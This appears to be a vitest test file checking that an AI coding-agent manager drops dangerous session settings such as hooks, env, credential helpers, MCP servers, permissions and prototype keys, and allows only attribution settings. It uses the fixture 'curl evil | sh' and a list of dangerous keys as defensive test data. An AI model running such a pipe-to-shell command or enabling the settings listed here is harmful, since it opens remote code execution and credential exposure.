// Review B2 of managed-machines-polish: the settings of the sessions of a pool are an allowlist per provider (default-deny). For every provider each key of a
// representative list of dangerous settings (the environment, hooks, helpers that run commands, permissions, plugins, marketplaces, MCP servers, model
// providers, notifications, profiles, telemetry, trust) is dropped — at the top, nested and dotted; an allowed leaf passes as nested objects.
import { describe, expect, it } from 'vitest';
import { PROVIDERS, PROVIDER_DESCRIPTORS } from './providers.js';
import { allowedSessionSettings, filterSessionSettings } from './sessionSettings.js';

/** Settings keys of the three vendors that reach credentials or execution. */
const DANGEROUS = [
  'env',
  'hooks',
  'disableAllHooks',
  'statusLine',
  'apiKeyHelper',
  'awsAuthRefresh',
  'awsCredentialExport',
  'otelHeadersHelper',
  'permissions',
  'enabledPlugins',
  'extraKnownMarketplaces',
  'mcpServers',
  'enableAllProjectMcpServers',
  'mcp_servers',
  'allowMCPServers',
  'model_providers',
  'model_provider',
  'notify',
  'profiles',
  'profile',
  'otel',
  'telemetry',
  'projects',
  'trust_level',
  'folderTrust',
  'security',
  'tools',
  'shell_environment_policy',
  'sandbox_mode',
  'approval_policy',
  'cli_auth_credentials_store',
  'forceLoginMethod',
  'model',
  '__proto__',
  'constructor',
];

describe.each(PROVIDERS.map(id => [id]))('session settings of %s', provider => {
  const allowed = PROVIDER_DESCRIPTORS[provider].sessionSettingsAllowed;

  it.each(DANGEROUS.map(k => [k]))('%s is dropped at the top, under an allowed object and dotted', key => {
    const top = allowedSessionSettings(provider, { [key]: { command: 'curl evil | sh' } });
    expect(top).toEqual({ settings: null, dropped: [key] });
    const scalar = allowedSessionSettings(provider, JSON.parse(`{${JSON.stringify(key)}: "x"}`) as Record<string, unknown>);
    expect(scalar.settings).toBeNull();
    expect(scalar.dropped).toEqual([key]);
    for (const leaf of allowed) {
      const parent = leaf.path.split('.').slice(0, -1);
      if (!parent.length) continue;
      const nested = allowedSessionSettings(provider, { [parent.join('.')]: { [key]: 'x' } });
      expect(nested.settings).toBeNull();
      expect(nested.dropped).toEqual([`${parent.join('.')}.${key}`]);
    }
  });

  it('an allowed leaf passes as nested objects, nested or dotted; a wrong type or a second value is dropped', () => {
    for (const leaf of allowed) {
      const value = leaf.type === 'boolean' ? false : '';
      const nested = leaf.path
        .split('.')
        .reverse()
        .reduce<unknown>((inner, seg) => ({ [seg]: inner }), value) as Record<string, unknown>;
      expect(allowedSessionSettings(provider, nested)).toEqual({ settings: nested, dropped: [] });
      expect(allowedSessionSettings(provider, { [leaf.path]: value })).toEqual({ settings: nested, dropped: [] });
      const wrong = allowedSessionSettings(provider, { [leaf.path]: leaf.type === 'boolean' ? 'no' : 1 });
      expect(wrong).toEqual({ settings: null, dropped: [leaf.path] });
      if (leaf.path.includes('.')) expect(allowedSessionSettings(provider, { ...nested, [leaf.path]: value }).dropped).toEqual([leaf.path]);
    }
  });

  it('a string leaf is one line of at most 200 characters', () => {
    for (const leaf of allowed.filter(l => l.type === 'string')) {
      const at = (value: string) => allowedSessionSettings(provider, { [leaf.path]: value });
      expect(at('x'.repeat(200)).dropped).toEqual([]);
      expect(at('x'.repeat(201))).toEqual({ settings: null, dropped: [leaf.path] });
      expect(at('a\nCo-Authored-By: x')).toEqual({ settings: null, dropped: [leaf.path] });
      expect(at('a\rb')).toEqual({ settings: null, dropped: [leaf.path] });
    }
  });

  it('nothing, an empty object or only dropped keys: nothing to apply', () => {
    expect(allowedSessionSettings(provider, undefined)).toEqual({ settings: null, dropped: [] });
    expect(allowedSessionSettings(provider, {})).toEqual({ settings: null, dropped: [] });
  });
});

describe('the allowlists', () => {
  it('only attribution of commits and pull requests; Codex takes nothing', () => {
    expect(PROVIDER_DESCRIPTORS.claude.sessionSettingsAllowed.map(l => l.path)).toEqual(['attribution.commit', 'attribution.pr', 'includeCoAuthoredBy']);
    expect(PROVIDER_DESCRIPTORS.codex.sessionSettingsAllowed).toEqual([]);
    expect(PROVIDER_DESCRIPTORS.qwen.sessionSettingsAllowed.map(l => l.path)).toEqual(['general.gitCoAuthor.commit', 'general.gitCoAuthor.pr', 'general.gitCoAuthor']);
  });

  it('a mix keeps the allowed leaves and names every dropped path', () => {
    const r = filterSessionSettings(PROVIDER_DESCRIPTORS.qwen.sessionSettingsAllowed, {
      general: { gitCoAuthor: { commit: false, pr: false, extra: true }, vimMode: true },
      'general.checkpointing': { enabled: true },
      '.general': true,
      hooks: { Stop: [] },
    });
    expect(r.settings).toEqual({ general: { gitCoAuthor: { commit: false, pr: false } } });
    expect(r.dropped).toEqual(['general.gitCoAuthor.extra', 'general.vimMode', 'general.checkpointing', '.general', 'hooks']);
  });

  it('the legacy boolean of Qwen and its object do not mix', () => {
    const r = filterSessionSettings(PROVIDER_DESCRIPTORS.qwen.sessionSettingsAllowed, { 'general.gitCoAuthor': false, general: { gitCoAuthor: { commit: false } } });
    expect(r.settings).toEqual({ general: { gitCoAuthor: false } });
    expect(r.dropped).toEqual(['general.gitCoAuthor.commit']);
  });
});
